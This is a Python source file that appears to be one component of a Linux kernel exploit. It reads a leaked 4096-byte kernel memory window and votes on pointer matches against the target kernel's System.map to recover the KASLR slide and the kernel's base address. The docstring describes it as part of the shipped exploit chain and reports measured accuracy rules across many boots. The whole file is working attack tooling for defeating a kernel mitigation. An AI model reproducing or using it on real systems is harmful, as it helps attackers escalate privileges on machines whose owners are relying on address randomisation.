#!/usr/bin/env python3
"""tf2_slide.py -- wire-only KASLR-slide vote from ONE leaked 4096-byte window.

Input : a blob (the 4096-byte leak of an armed slot, or any window of it).
Output: accept / slide / the list of pointers that vote (blob offset, symbol
        name, symbol offset), plus the runner-up and the reason.
Nothing here reads /proc/kcore or /proc/kallsyms: the only external data is
slide2.py's embedded System.map (a *constant* of the target kernel build, the
same table the exploit already ships).

Why one file: the probe (tf2_probe.py) imports this module to score live
windows, so the measured rate and the shipped rule are the same code.

The vote is slide2's scoreboard restricted to the *pass-1* window
[0xffffffff80000000, 0xffffffffc0000000): a module pointer (0xffffffffc0...)
can never appear there, and the top 19 slides are only lost above it.

Rules available (all measured in tf2_slide_findings.md):
    r2x2    >=2 hits, best >= 2 * second
    r3x3    >=3 hits, best >= 3 * second
    r3x3    >=3 hits, best >= 3 * second      <- DEFAULT (0 wrong / 6167)
    r4x3    >=4 hits, best >= 3 * second      <- conservative (0 / 6167)
    r4x4    >=4 hits, best >= 4 * second
    r6x3    >=6 hits, best >= 3 * second
    shape   r2x2 + >=1 well-formed struct kobject chunk (ktype + name)
  "hits" is the number of pass-1 qwords that land exactly on a symbol start
  for one slide; "second" is the same count for the runner-up slide.

WHY r3x3 IS THE DEFAULT.  On 6167 non-slide windows (4596 random physical
pages, 371 real slab pages, 1200 synthetic pages of uniform canonical words,
4 boots) r3x3/r4x3 never accepted a wrong slide; r2x2 accepted 3 wrong ones,
2 of them on real slab pages (5.4e-3), so r2x2 must not decide alone.
r2x2 remains useful for the TWO-window path: two independent windows that
agree on the same slide cannot both be fooled by one isolated 2-hit
coincidence (the false-accept probability squares).  It also recalls one real
page shape that r3x3 rejects (a mixed page voting 16 hits vs a 7-hit runner-up,
measured).
"""
import collections
import json
import os
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)

import slide2 as S2                                              # noqa: E402

KTEXT = S2.KTEXT                    # 0xffffffff81000000 (unslid _text)
KSTEP = S2.KSTEP                    # 0x200000
SLIDE_MAX = S2.SLIDE_MAX            # 0x40000000
IMAGE_HI = S2.IMAGE_HI              # 0x2800000
WIN = (S2.WIN_LO, S2.WIN_HI_BRIEF)  # pass 1

# ``min_distinct`` is measured, not assumed: the most common text-rich page on
# this target is a page of struct vm_area_struct, where the SAME vm_ops pointer
# repeats once per object (18 identical words on a 20-object page).  Requiring
# 2 distinct symbols would throw that page away, so the ratio test carries the
# burden and ``min_distinct`` only counts distinct symbol offsets as evidence.
RULES = {
    "r2x2": dict(min_hits=2, ratio=2, min_distinct=1, shape=False),
    "r3x3": dict(min_hits=3, ratio=3, min_distinct=1, shape=False),
    "r4x3": dict(min_hits=4, ratio=3, min_distinct=1, shape=False),
    "r4x4": dict(min_hits=4, ratio=4, min_distinct=1, shape=False),
    "r6x3": dict(min_hits=6, ratio=3, min_distinct=1, shape=False),
    "shape": dict(min_hits=2, ratio=2, min_distinct=1, shape=True),
}

NAMES = S2.NICE_NAMES


def _sym_name(off):
    return NAMES.get(off, "+%#x" % off)


def iter_words(blob, residue, win=WIN):
    yield from S2._iter_words(blob, residue, win)


def evidence(blob, residue, win=WIN):
    """{slide: [(blob_off, symbol_off, word)]} for every symbol-start match."""
    buckets = S2._buckets()
    ev = collections.defaultdict(list)
    for o, q in S2._iter_words(blob, residue, win):
        t = q - KTEXT
        if t < 0:
            continue
        bucket = buckets.get(t % KSTEP)
        if not bucket:
            continue
        i = _bisect(bucket, t)
        j = _bisect(bucket, t - SLIDE_MAX)
        for k in range(j, i):
            ev[t - bucket[k]].append((o, bucket[k], q))
    return ev


def _bisect(seq, x):
    lo, hi = 0, len(seq)
    while lo < hi:
        mid = (lo + hi) // 2
        if seq[mid] <= x:
            lo = mid + 1
        else:
            hi = mid
    return lo


def classify_words(blob):
    """Counts of the qword classes in the blob, at every alignment (diagnostic;
    the vote itself only uses the pass-1 alignment it selected)."""
    lo = S2.WIN_LO
    mod_lo, mod_hi = S2.WIN_HI_BRIEF, S2.WIN_HI
    out = dict(core=0, module=0, heap=0, zero=0, other=0)
    for o in range(0, len(blob) - 7, 8):
        q = struct.unpack_from("<Q", blob, o)[0]
        if q == 0:
            out["zero"] += 1
        elif lo <= q < mod_lo:
            out["core"] += 1
        elif mod_lo <= q < mod_hi:
            out["module"] += 1
        elif q >> 47 == 0x1ffff:                      # 0xffff8000.. direct map
            out["heap"] += 1
        else:
            out["other"] += 1
    return out


def score(blob, residue=None, win=WIN, all_residues=False):
    """Best slide of the scoreboard, with the evidence that produced it."""
    counts = S2.residue_counts(blob, win)
    cand = list(range(8)) if all_residues else (
        [residue] if residue is not None else
        ([counts.index(max(counts))] if any(counts) else []))
    best = None
    for r in cand:
        ev = evidence(blob, r, win)
        if not ev:
            continue
        top = sorted(ev.items(), key=lambda kv: (-len(kv[1]), kv[0]))
        sl, evs = top[0]
        hits = len(evs)
        second = len(top[1][1]) if len(top) > 1 else 0
        n_words = sum(1 for _ in S2._iter_words(blob, r, win))
        cur = dict(slide=sl, hits=hits, second=second, second_slide=top[1][0]
                   if len(top) > 1 else None, residue=r, n_words=n_words,
                   ev=[dict(blob_off=o, off=off, sym=_sym_name(off),
                            word="%#x" % q) for o, off, q in ev[sl]],
                   counts=counts)
        if best is None or (cur["hits"], -cur["second"]) > (best["hits"],
                                                            -best["second"]):
            best = cur
    return best


def vote(blob, rule="r3x3", residue=None, win=WIN, all_residues=False,
         reader=None):
    """(accept, info).  info['accepted'] is the decision; info['reason'] why."""
    spec = RULES[rule] if isinstance(rule, str) else dict(rule)
    info = dict(rule=rule if isinstance(rule, str) else "custom", blob_len=len(blob),
                accepted=False, slide=None, reason="", hits=0, second=0,
                distinct=0, words=(), chunks=())
    if len(blob) < 64:
        info["reason"] = "short blob (%d B)" % len(blob)
        return False, info
    b = score(blob, residue=residue, win=win, all_residues=all_residues)
    if b is None:
        info["reason"] = "no word in the pass-1 window"
        return False, info
    info.update(slide=b["slide"], hits=b["hits"], second=b["second"],
                second_slide=b["second_slide"], residue=b["residue"],
                n_words=b["n_words"], counts=b["counts"])
    offs = {e["off"] for e in b["ev"]}
    info["distinct"] = len(offs)
    info["words"] = b["ev"]
    if b["hits"] < spec["min_hits"]:
        info["reason"] = "too few hits (%d < %d)" % (b["hits"], spec["min_hits"])
        return False, info
    if b["hits"] < spec["ratio"] * max(b["second"], 1):
        info["reason"] = "ambiguous (%d < %d x %d)" % (b["hits"],
                                                       spec["ratio"], b["second"])
        return False, info
    if len(offs) < spec["min_distinct"]:
        info["reason"] = "only %d distinct symbol(s) (%d needed)" % (
            len(offs), spec["min_distinct"])
        return False, info
    if spec["shape"]:
        info["chunks"] = S2.kobject_chunks(blob, b["slide"], reader=reader)
        if not info["chunks"]:
            info["reason"] = "shape check failed (no well-formed kobject chunk)"
            return False, info
    info["accepted"] = True
    info["reason"] = "accepted"
    return True, info


def main(argv):
    args = [a for a in argv[1:] if not a.startswith("-")]
    rule = "r3x3"
    all_res = "--all-residues" in argv
    for a in argv[1:]:
        if a.startswith("--rule="):
            rule = a.split("=", 1)[1]
    if not args:
        print(__doc__)
        return 2
    with open(args[0], "rb") as fh:
        blob = fh.read()
    acc, info = vote(blob, rule=rule, all_residues=all_res)
    out = dict(header=dict(path=args[0], argc=len(argv)), accepted=acc)
    out.update(info)
    print(json.dumps(out, indent=1, sort_keys=True, default=str))
    if acc:
        print("_text = %#x  (slide %#x), %d hit(s), %d distinct symbol(s)"
              % (KTEXT + info["slide"], info["slide"], info["hits"],
                 info["distinct"]), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
